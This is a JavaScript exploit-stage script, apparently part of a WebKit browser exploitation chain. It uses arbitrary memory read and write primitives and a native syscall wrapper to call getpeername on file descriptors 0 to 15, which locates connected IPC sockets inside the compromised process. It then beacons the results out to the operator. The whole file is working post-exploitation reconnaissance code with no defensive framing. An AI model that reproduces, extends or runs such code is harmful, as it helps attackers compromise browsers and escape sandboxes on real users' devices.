// probe459 — identify connected sockets (WebKit IPC socketpair) via getpeername.
// probe446 read struct stat at the wrong offset (all modes 0). getpeername(fd,
// sockaddr, &len) returns 0 only for a connected socket, so it is layout-free.
// fds 0..15, distinct sa/len buffers; beacon ret and sa_family.
// Rounds: 0 init len buffers + open nothing | 1 getpeername 0..15 | 2 summary
const SYS = { getpeername: 31 };
const N = 16;
let sa = 0, lens = 0;
let rets = [], fam = [];
function poc_prepare() {
  sa = malloc(N * 0x80);
  lens = malloc(N * 4);
  for (let i = 0; i < N; i++) { write32(lens + i * 4, 0x80); write32(sa + i * 0x80, 0); write32(sa + i * 0x80 + 4, 0); }
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const c = [];
    for (let i = 0; i < N; i++) c.push({ rax: SYS.getpeername, address: t.syscall_wrapper, args: [i, sa + i * 0x80, lens + i * 4], tag: 'g' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) return false;
  if (R === 1) {
    for (let i = 0; i < N; i++) {
      rets[i] = n(v[1 + i]);
      let f = -1;
      try { f = read_uint8(read_memory(sa + i * 0x80 + 1, 1, 'sa'), 0); } catch (e) {}
      fam[i] = f;
    }
    return false;
  }
  const parts = [];
  for (let i = 0; i < N; i++) if (rets[i] === 0) parts.push(`${i}:fam=${fam[i]}`);
  beacon('P459', `connected=${parts.join(',') || 'none'}|rets=${rets.join(',')}`);
  return false;
}
function poc_finish() {}
